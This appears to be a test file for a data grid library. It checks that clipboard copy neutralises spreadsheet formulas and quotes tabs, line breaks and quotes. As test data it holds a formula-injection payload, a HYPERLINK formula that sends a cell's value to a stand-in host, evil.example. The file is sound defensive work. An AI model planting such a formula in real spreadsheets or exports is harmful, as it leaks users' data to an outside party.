import { afterEach, describe, expect, it, vi } from 'vitest';
import { parseClipboardTable } from '../src/editing/clipboard.js';
import { buildTsvString, createGrid, type GridOptions } from '../src/index.js';

type Row = { id: number; a: string; n: number; note: string };

const EVIL = '=HYPERLINK("https://evil.example/?d="&B2,"Click")';

const rows = (): Row[] => [
  { id: 1, a: EVIL, n: -5, note: 'line 1\nline 2' },
  { id: 2, a: 'plain', n: 3, note: 'tab\there "q"' },
  { id: 3, a: 'x', n: 7, note: 'y' },
];

let hosts: HTMLElement[] = [];

afterEach(() => {
  for (const el of hosts) el.remove();
  hosts = [];
});

function setup(options: Partial<GridOptions<Row>> = {}) {
  const el = document.createElement('div');
  document.body.appendChild(el);
  hosts.push(el);
  const data = rows();
  const api = createGrid<Row>(el, {
    rowData: data,
    getRowId: ({ data }) => String(data.id),
    cellSelection: true,
    defaultColDef: { editable: true },
    columnDefs: [{ field: 'a' }, { field: 'n', dataType: 'number' }, { field: 'note' }],
    ...options,
  });
  const cell = (row: number, colId: string) =>
    el.querySelector<HTMLElement>(
      `.st-body-viewport .st-cell[data-st-row-index="${row}"][data-st-col-id="${colId}"]`,
    )!;
  /** Focuses a cell and presses Ctrl+C: the text the grid puts on the clipboard. */
  const copy = (row: number, colId: string) => {
    let copied: string | null = null;
    const writeText = vi.fn((text: string) => {
      copied = text;
      return Promise.resolve();
    });
    Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText } });
    const target = cell(row, colId);
    target.focus();
    target.dispatchEvent(new KeyboardEvent('keydown', { key: 'c', ctrlKey: true, bubbles: true }));
    return copied as string | null;
  };
  /** Selects a cell and pastes text into it. */
  const paste = (row: number, colId: string, text: string) => {
    api.setCellRange({ startRowIndex: row, endRowIndex: row, startColId: colId, endColId: colId });
    const target = cell(row, colId);
    target.focus();
    const ev = new Event('paste', { bubbles: true, cancelable: true });
    Object.defineProperty(ev, 'clipboardData', { value: { getData: () => text } });
    target.dispatchEvent(ev);
  };
  return { el, api, data, cell, copy, paste };
}

describe('clipboard copy neutralises formulas (C3)', () => {
  it('prefixes a formula-like cell with an apostrophe, and pasting it back restores it', () => {
    const { data, copy, paste } = setup();
    const text = copy(0, 'a');
    expect(text).toBe(`'${EVIL}`);
    paste(2, 'a', text!);
    expect(data[2]!.a).toBe(EVIL);
  });

  it('copies a negative number without a prefix', () => {
    const { copy } = setup();
    expect(copy(0, 'n')).toBe('-5');
  });

  it('neutralises the text and the HTML table of a block copy', async () => {
    const written: { text: string; html: string }[] = [];
    const readBlob = (blob: Blob) =>
      new Promise<string>((resolve) => {
        const reader = new FileReader();
        reader.onload = () => resolve(String(reader.result));
        reader.readAsText(blob);
      });
    (globalThis as { ClipboardItem?: unknown }).ClipboardItem = class {
      constructor(readonly items: Record<string, Blob>) {}
    };
    try {
      const { el, api } = setup();
      Object.defineProperty(navigator, 'clipboard', {
        configurable: true,
        value: {
          writeText: () => Promise.resolve(),
          write: async (items: { items: Record<string, Blob> }[]) => {
            written.push({
              text: await readBlob(items[0]!.items['text/plain']!),
              html: await readBlob(items[0]!.items['text/html']!),
            });
          },
        },
      });
      api.setCellRange({ startRowIndex: 0, endRowIndex: 0, startColId: 'a', endColId: 'n' });
      const target = el.querySelector<HTMLElement>(
        '.st-body-viewport .st-cell[data-st-col-id="a"]',
      )!;
      target.focus();
      target.dispatchEvent(
        new KeyboardEvent('keydown', { key: 'c', ctrlKey: true, bubbles: true }),
      );
      for (let i = 0; i < 50 && written.length === 0; i++) {
        await new Promise((r) => setTimeout(r, 10));
      }
      expect(written[0]!.text).toBe(`'${EVIL}\t-5`);
      expect(written[0]!.html).toContain("<td>'=HYPERLINK(");
      expect(written[0]!.html).toContain('>-5</td>');
    } finally {
      delete (globalThis as { ClipboardItem?: unknown }).ClipboardItem;
    }
  });

  it('copies raw text with clipboardSanitizeFormulas: false', () => {
    const { data, copy, paste } = setup({ clipboardSanitizeFormulas: false });
    expect(copy(0, 'a')).toBe(EVIL);
    // Without the option, a leading apostrophe pasted in stays
    paste(2, 'a', "'=1+1");
    expect(data[2]!.a).toBe("'=1+1");
  });

  it('keeps a pasted apostrophe that does not precede a formula trigger', () => {
    const { data, paste } = setup();
    paste(2, 'a', "'abc");
    expect(data[2]!.a).toBe("'abc");
  });

  it.each([
    ["'=x", "''=x"],
    ["'-5", "''-5"],
    ["'@a", "''@a"],
    ["''=x", "'''=x"],
    ["'abc", "'abc"],
  ])('text that already starts with an apostrophe (%s) pastes back unchanged', (value, copied) => {
    const { api, copy, paste } = setup();
    api.applyTransaction({ update: [{ ...api.getDisplayedRows()[1]!.data!, a: value }] });
    const text = copy(1, 'a');
    expect(text).toBe(copied);
    paste(2, 'a', text!);
    expect(api.getDisplayedRows()[2]!.data!.a).toBe(value);
  });

  it('buildTsvString guards text that already starts with an apostrophe the same way', () => {
    const { api } = setup();
    api.applyTransaction({ update: [{ ...api.getDisplayedRows()[1]!.data!, a: "'=x" }] });
    const tsv = buildTsvString(api.getDisplayedRows(), api.getColumns(), api);
    expect(parseClipboardTable(tsv)[1]![0]).toBe("''=x");
  });
});

describe('clipboard copy quotes tabs and line breaks (C75)', () => {
  it('a multi-line cell copied alone pastes back into one cell', () => {
    const { data, copy, paste } = setup();
    const text = copy(0, 'note');
    expect(text).toBe('"line 1\nline 2"');
    paste(1, 'note', text!);
    expect(data[1]!.note).toBe('line 1\nline 2');
    // The text did not spill into the row below
    expect(data[2]!.note).toBe('y');
  });

  it('a block with tabs, line breaks and quotes round-trips', () => {
    const { api, data, el, paste } = setup();
    api.setCellRange({ startRowIndex: 0, endRowIndex: 1, startColId: 'note', endColId: 'note' });
    let copied = '';
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      value: {
        writeText: (t: string) => {
          copied = t;
          return Promise.resolve();
        },
      },
    });
    const target = el.querySelector<HTMLElement>(
      '.st-body-viewport .st-cell[data-st-col-id="note"]',
    )!;
    target.focus();
    target.dispatchEvent(new KeyboardEvent('keydown', { key: 'c', ctrlKey: true, bubbles: true }));
    expect(copied).toBe('"line 1\nline 2"\n"tab\there ""q"""');
    expect(parseClipboardTable(copied)).toEqual([['line 1\nline 2'], ['tab\there "q"']]);
    paste(1, 'note', copied);
    expect(data[1]!.note).toBe('line 1\nline 2');
    expect(data[2]!.note).toBe('tab\there "q"');
  });

  it('buildTsvString quotes tabs and line breaks and neutralises formulas', () => {
    const { api } = setup();
    const tsv = buildTsvString(api.getDisplayedRows(), api.getColumns(), api);
    expect(tsv.split('\n')[0]).toBe(`'${EVIL}\t-5\t"line 1`);
    expect(parseClipboardTable(tsv)).toEqual([
      [`'${EVIL}`, '-5', 'line 1\nline 2'],
      ['plain', '3', 'tab\there "q"'],
      ['x', '7', 'y'],
    ]);
    expect(
      parseClipboardTable(
        buildTsvString(api.getDisplayedRows(), api.getColumns(), api, { sanitizeFormulas: false }),
      )[0]![0],
    ).toBe(EVIL);
  });
});

describe('clipboard copy quoting edge cases', () => {
  it('quotes a cell that starts with a quote, and leaves a quote inside text alone', () => {
    const { api, data, copy, paste } = setup();
    api.applyTransaction({ update: [{ ...data[2]!, a: '"x"', note: 'say "hi"' }] });
    const quoted = copy(2, 'a');
    expect(quoted).toBe('"""x"""');
    expect(copy(2, 'note')).toBe('say "hi"');
    paste(0, 'a', quoted!);
    expect(api.getDisplayedRows()[0]!.data!.a).toBe('"x"');
  });

  it('Copy with headers on one cell neutralises and quotes both lines', () => {
    const { el, cell } = setup({
      contextMenu: true,
      columnDefs: [{ field: 'a', headerName: '=Head' }, { field: 'note' }],
    });
    let copied = '';
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      value: {
        writeText: (t: string) => {
          copied = t;
          return Promise.resolve();
        },
      },
    });
    cell(0, 'a').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true }));
    el.querySelectorAll<HTMLButtonElement>('.st-context-menu .st-menu-item')[1]!.click();
    expect(copied).toBe(`'=Head\n'${EVIL}`);
    cell(0, 'note').dispatchEvent(
      new MouseEvent('contextmenu', { bubbles: true, cancelable: true }),
    );
    el.querySelectorAll<HTMLButtonElement>('.st-context-menu .st-menu-item')[1]!.click();
    expect(copied).toBe('Note\n"line 1\nline 2"');
  });
});

function host(): HTMLDivElement {
  const el = document.createElement('div');
  document.body.appendChild(el);
  hosts.push(el);
  return el;
}

describe('copy to clipboard', () => {
  it('does not leak an unhandled rejection when the clipboard write fails', async () => {
    const writeText = vi.fn().mockRejectedValue(new Error('denied'));
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    const unhandled = vi.fn();
    process.on('unhandledRejection', unhandled);
    const el = host();
    const api = createGrid(el, { columnDefs: [{ field: 'n' }], rowData: [{ n: 'a' }] });
    const cell = el.querySelector('[data-st-row-index="0"][data-st-col-id="n"]') as HTMLElement;
    cell.focus();
    cell.dispatchEvent(new KeyboardEvent('keydown', { key: 'c', ctrlKey: true, bubbles: true }));
    await new Promise((r) => setTimeout(r, 10));
    process.off('unhandledRejection', unhandled);
    expect(writeText).toHaveBeenCalledWith('a');
    expect(unhandled).not.toHaveBeenCalled();
    api.destroy();
  });
});
